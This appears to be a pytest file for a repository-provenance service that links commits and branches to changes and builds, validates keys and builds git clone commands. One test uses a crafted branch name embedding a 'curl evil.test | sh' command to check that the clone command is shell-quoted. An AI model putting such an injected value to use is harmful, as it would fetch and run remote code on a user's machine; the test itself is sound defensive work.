"""REPO PROVENANCE (BOSSAPP-1577, T14): the Repo tab's PR and build chips, Clone, and the
"This app · Whole repo" scope, from what BOSS records. The rules are pure and tested here.

  * a commit belongs to the change it merged as, else the change whose head it is;
  * a branch belongs to its newest change (an open one first) and its build;
  * a `boss/code/<run_id>` branch names its build even with no change yet;
  * keys are names only, and at most MAX_KEYS of them;
  * the app scope applies only to the repository it was recorded for.
"""
from __future__ import annotations

import pytest

from boss_engine.services import repo_provenance as rp
from boss_engine.services.repo_browse import RepoBrowseError

P = "p1"
A, B, C = "a" * 40, "b" * 40, "c" * 40
CHANGES = [
    {"number": 2, "state": "merged", "title": "Hot reload", "branch": "feat/reload", "head_sha": B,
     "merged_sha": A, "run_id": "crun_old", "github_pr_url": None},
    {"number": 3, "state": "open", "title": "Rate limit", "branch": "feat/rate", "head_sha": C,
     "merged_sha": None, "run_id": "crun_new", "github_pr_url": "https://github.com/acme/web/pull/7"},
    {"number": 1, "state": "closed", "title": "Old try", "branch": "feat/rate", "head_sha": None,
     "merged_sha": None, "run_id": None, "github_pr_url": None},
]
RUNS = [{"id": "crun_old", "title": "Reload tenants", "status": "completed"},
        {"id": "crun_new", "title": "Rate limit", "status": "running"},
        {"id": "crun_solo", "title": "A fresh build", "status": "running"}]


def test_a_commit_is_linked_to_the_change_it_merged_as_or_heads():
    out = rp.links_from(P, CHANGES, RUNS, [A, C[:7], "d" * 40], [])
    assert out["commits"][A]["change"]["number"] == 2
    assert out["commits"][A]["change"]["href"] == "/changes/p1/2"
    assert out["commits"][A]["run"]["href"] == "/?project_id=p1&area=project&drawer=build:crun_old"
    assert out["commits"][C[:7]]["change"]["number"] == 3          # a short sha: a prefix match
    assert out["commits"][C[:7]]["change"]["pr_url"] == "https://github.com/acme/web/pull/7"
    assert "d" * 40 not in out["commits"]


def test_a_branch_is_its_newest_open_change_and_its_build():
    out = rp.links_from(P, CHANGES, RUNS, [], ["feat/rate", "main", "boss/code/crun_solo", "boss/code/nope"])
    assert out["branches"]["feat/rate"]["change"]["number"] == 3   # open beats the closed #1
    assert out["branches"]["feat/rate"]["run"]["title"] == "Rate limit"
    assert out["branches"]["boss/code/crun_solo"] == {"change": None, "run": {
        "id": "crun_solo", "title": "A fresh build", "status": "running",
        "href": "/?project_id=p1&area=project&drawer=build:crun_solo"}}
    assert "main" not in out["branches"] and "boss/code/nope" not in out["branches"]


@pytest.mark.parametrize("bad", ["--all", "HEAD~1", "a..b", "x y"])
def test_branch_keys_are_names(bad):
    with pytest.raises(RepoBrowseError):
        rp.clean_keys([bad], "branch")


def test_sha_keys_are_shas_and_capped():
    assert rp.clean_keys([A.upper()[:7], ""], "sha") == [A[:7]]
    with pytest.raises(RepoBrowseError):
        rp.clean_keys(["main"], "sha")
    with pytest.raises(RepoBrowseError):
        rp.clean_keys([A] * (rp.MAX_KEYS + 1), "sha")


def test_the_app_scope_is_for_its_own_repository_only():
    scope = {"repository": "acme/mono", "scoped": True, "roots": ["hello-api"]}
    assert rp.scope_words(scope, "acme/mono") == {"scoped": True, "roots": ["hello-api"], "label": "hello-api/"}
    assert rp.scope_words(scope, "acme/other")["scoped"] is False
    assert rp.scope_words({**scope, "scoped": False}, "acme/mono")["roots"] == []


def test_clone_says_the_command_with_the_default_branch():
    assert rp.clone_words("https://github.com/acme/web.git", "trunk")["command"] == \
        "git clone https://github.com/acme/web.git --branch trunk"
    assert rp.clone_words("http://boss/git/p1.git", None)["command"] == "git clone http://boss/git/p1.git"


def test_a_clone_url_never_carries_a_credential():
    tok = "x-access-token:ghs_" + "0" * 20
    out = rp.clone_words(f"https://{tok}@github.com/acme/web.git", "main")
    assert out["url"] == "https://github.com/acme/web.git"
    assert "ghs_" not in out["command"] and "@" not in out["command"]
    assert rp.no_credentials("https://ghe.acme.test/acme/web") == "https://ghe.acme.test/acme/web"


def test_the_clone_command_quotes_a_branch_a_shell_would_run():
    """`;`, `$` and `|` are legal in a git ref name: the pasted command never runs them."""
    import shlex

    evil = "x;curl${IFS}evil.test|sh"
    cmd = rp.clone_words("https://github.com/acme/web.git", evil)["command"]
    assert shlex.split(cmd) == ["git", "clone", "https://github.com/acme/web.git", "--branch", evil]


def test_clone_is_on_the_host_of_the_bindings_own_connection(monkeypatch):
    """A GitHub Enterprise Server binding clones from its server, never github.com."""
    from boss_engine.services import github_connections, project_scope

    seen = {}

    def base(c, project_id, owner, repo):
        seen.update(project=project_id, owner=owner, repo=repo)
        return "https://ghe.acme.test/api/v3"

    monkeypatch.setattr(github_connections, "api_base_for_repository", base)
    monkeypatch.setattr(project_scope, "of", lambda c, p: {})
    out = rp.about(object(), P, {"full_name": "acme/web", "owner": "acme", "default_branch": "main", "role": "primary"})
    assert seen == {"project": P, "owner": "acme", "repo": "web"}
    assert out["clone"]["url"] == "https://ghe.acme.test/acme/web.git"
    assert out["clone"]["web_url"] == "https://ghe.acme.test/acme/web"
    assert out["clone"]["command"] == "git clone https://ghe.acme.test/acme/web.git --branch main"
